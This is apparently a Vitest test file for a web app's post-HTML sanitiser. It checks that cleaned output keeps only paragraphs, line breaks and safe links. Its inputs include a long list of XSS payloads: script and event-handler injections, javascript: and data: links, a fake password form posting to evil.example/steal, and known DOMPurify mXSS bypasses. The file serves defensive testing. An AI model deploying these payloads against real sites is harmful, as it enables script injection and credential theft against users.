import { describe, expect, it } from 'vitest'
import { cleanPostHtml, postPlainText, postSource } from './postHtml'

const REL = 'nofollow noopener noreferrer ugc'

/**
 * What any cleaned post may hold: text, <p>, <br>, and <a> whose href (if
 * any) is http(s), opening in a new tab with no way back to the app.
 */
function expectHarmless(html: string) {
  const root = document.createElement('div')
  root.innerHTML = html
  const walker = document.createTreeWalker(root, NodeFilter.SHOW_ALL)
  for (let node = walker.nextNode(); node; node = walker.nextNode()) {
    expect([Node.ELEMENT_NODE, Node.TEXT_NODE]).toContain(node.nodeType)
    if (!(node instanceof Element)) continue
    expect(['P', 'BR', 'A']).toContain(node.tagName)
    for (const { name } of node.attributes) expect(['href', 'target', 'rel']).toContain(name)
    if (node.tagName === 'A') {
      const href = node.getAttribute('href')
      if (href !== null) expect(href).toMatch(/^https?:\/\//i)
      expect(node.getAttribute('target')).toBe('_blank')
      expect(node.getAttribute('rel')).toBe(REL)
    }
  }
  // Cleaning it again changes nothing: no markup that turns into other markup once parsed (mXSS).
  expect(cleanPostHtml(html)).toBe(html)
}

describe('cleanPostHtml', () => {
  it('keeps what the backend renders as it is', () => {
    const html = `<p>Hi,<br>see <a href="https://example.org/a?b=1&amp;c=2" target="_blank" rel="${REL}">https://example.org/a?b=1&amp;c=2</a></p><p>&lt;script&gt; is just text</p>`
    expect(cleanPostHtml(html)).toBe(html)
  })

  it('drops a script with its code', () => {
    expect(cleanPostHtml('<p>a</p><script>alert(document.cookie)</script><p>b</p>')).toBe('<p>a</p><p>b</p>')
  })

  it('drops a style sheet with its rules', () => {
    expect(cleanPostHtml('<style>body { display: none }</style><p>a</p>')).toBe('<p>a</p>')
  })

  it('keeps the text of a link to a script, without its href', () => {
    expect(cleanPostHtml('<a href="javascript:alert(1)">click</a>')).toBe(
      `<a target="_blank" rel="${REL}">click</a>`,
    )
  })

  it('makes every link open apart from the app, whatever it asked for', () => {
    expect(cleanPostHtml('<a href="https://ok.example" target="_self" rel="opener">ok</a>')).toBe(
      `<a href="https://ok.example" target="_blank" rel="${REL}">ok</a>`,
    )
  })

  // Each of these would run code, load something, restyle or take over the page,
  // or reach the app's globals if it were rendered as sent.
  describe.each([
    // Scripts
    ['a script element', '<script>alert(document.cookie)</script>'],
    ['a script split around another', '<scr<script>ipt>alert(1)</scr</script>ipt>'],
    ['a script in SVG', '<svg><script>alert(1)</script></svg>'],
    ['a script in a template', '<template><script>alert(1)</script><img src=x onerror=alert(1)></template>'],
    // Event handlers
    ['onerror on an image', '<img src=x onerror="alert(1)">'],
    ['handlers on an allowed tag', '<p onclick="alert(1)" onmouseover="alert(2)">hi</p>'],
    ['a handler on an allowed link', '<a href="https://ok.example" onclick="alert(1)">ok</a>'],
    ['onload on SVG', '<svg onload=alert(1)><circle r=10 /></svg>'],
    ['onfocus with autofocus', '<input autofocus onfocus="alert(1)">'],
    ['ontoggle on open details', '<details open ontoggle="alert(1)"><summary>x</summary></details>'],
    ['onbegin on SVG animation', '<svg><animate onbegin=alert(1) attributeName=x dur=1s>'],
    // Links that run code
    ['a javascript: link', '<a href="javascript:alert(1)">click</a>'],
    ['a mixed-case javascript: link', '<a href="JaVaScRiPt:alert(1)">click</a>'],
    ['a javascript: link after whitespace', '<a href=" \t\njavascript:alert(1)">click</a>'],
    ['an entity-encoded javascript: link', '<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">click</a>'],
    ['a javascript: link with a tab inside', '<a href="java&#x09;script:alert(1)">click</a>'],
    ['a data: link to a page', '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>'],
    ['a vbscript: link', '<a href="vbscript:msgbox(1)">click</a>'],
    ['a protocol-relative link', '<a href="//evil.example/">click</a>'],
    ['an xlink:href beside a good href', '<a xlink:href="javascript:alert(1)" href="https://ok.example">ok</a>'],
    ['SVG animation setting a javascript: href', '<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>click</text></a></svg>'],
    // Embedded pages and plugins
    ['an iframe', '<iframe src="https://evil.example"></iframe>'],
    ['an iframe with srcdoc', '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
    ['an iframe in SVG foreignObject', '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>'],
    ['object and embed', '<object data="javascript:alert(1)"></object><embed src="javascript:alert(1)">'],
    // Forms
    ['a form posting to a script', '<form action="javascript:alert(1)"><button>go</button></form>'],
    ['a button formaction', '<button formaction="javascript:alert(1)">go</button>'],
    ['a fake sign-in form', '<form action="https://evil.example/steal"><input name="password" type="password"><button>Sign in</button></form>'],
    // Taking over the document
    ['a meta refresh', '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">'],
    ['a base href', '<base href="https://evil.example/">'],
    ['a style sheet link', '<link rel="stylesheet" href="https://evil.example/x.css">'],
    ['a style element', '<style>body { background: url("https://evil.example/track") }</style>'],
    ['an inline style covering the page', '<p style="position:fixed;inset:0;background:url(javascript:alert(1))">cover</p>'],
    ['ids and names clobbering globals', '<p id="location">x</p><a name="cookie" id="__proto__" href="https://ok.example">ok</a>'],
    // Markup that parses into something else (mXSS)
    ['noscript hiding an image', '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>'],
    ['the MathML bypass of DOMPurify 2.0.0', '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>'],
    ['the form nesting bypass of DOMPurify 2.0.17', '<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>'],
    ['a comment hiding an image', '<!--<img src=x onerror=alert(1)>--><p>x</p>'],
    ['a CDATA section in HTML', '<![CDATA[<img src=x onerror=alert(1)>]]>'],
    ['an image in an attribute value', '<a href="https://ok.example" title="x><img src=x onerror=alert(1)>">ok</a>'],
    ['a textarea closed early', '<textarea></textarea><img src=x onerror=alert(1)></textarea>'],
  ])('%s', (_name, attack) => {
    it('comes out harmless', () => {
      expectHarmless(cleanPostHtml(attack))
    })
  })
})

describe('postPlainText', () => {
  it('keeps paragraphs and line breaks as lines, and links as their text', () => {
    expect(
      postPlainText('<p>Сесія 14 у неділю.<br>О 17:00.</p><p>Деталі: <a href="https://x.test">тут</a></p>'),
    ).toBe('Сесія 14 у неділю.\nО 17:00.\nДеталі: тут')
  })

  it('keeps text outside paragraphs, each part on its own line', () => {
    expect(postPlainText('Вступ<p>Суть</p>Кінець')).toBe('Вступ\nСуть\nКінець')
    expect(postPlainText('<p>Перший</p>\n<p>Другий</p>')).toBe('Перший\nДругий')
  })

  it('runs nothing and drops markup', () => {
    expect(postPlainText('<img src=x onerror="alert(1)"><b>жирно</b> <script>alert(1)</script>')).toBe('жирно')
  })
})

describe('postSource', () => {
  it('gives back the words a post was written with', () => {
    expect(
      postSource('<p>One &lt;b&gt;<br>two <a href="https://example.org/a?b=1&amp;c=2">https://example.org/a?b=1&amp;c=2</a></p><p>Three</p>'),
    ).toBe('One <b>\ntwo https://example.org/a?b=1&c=2\n\nThree')
  })
})
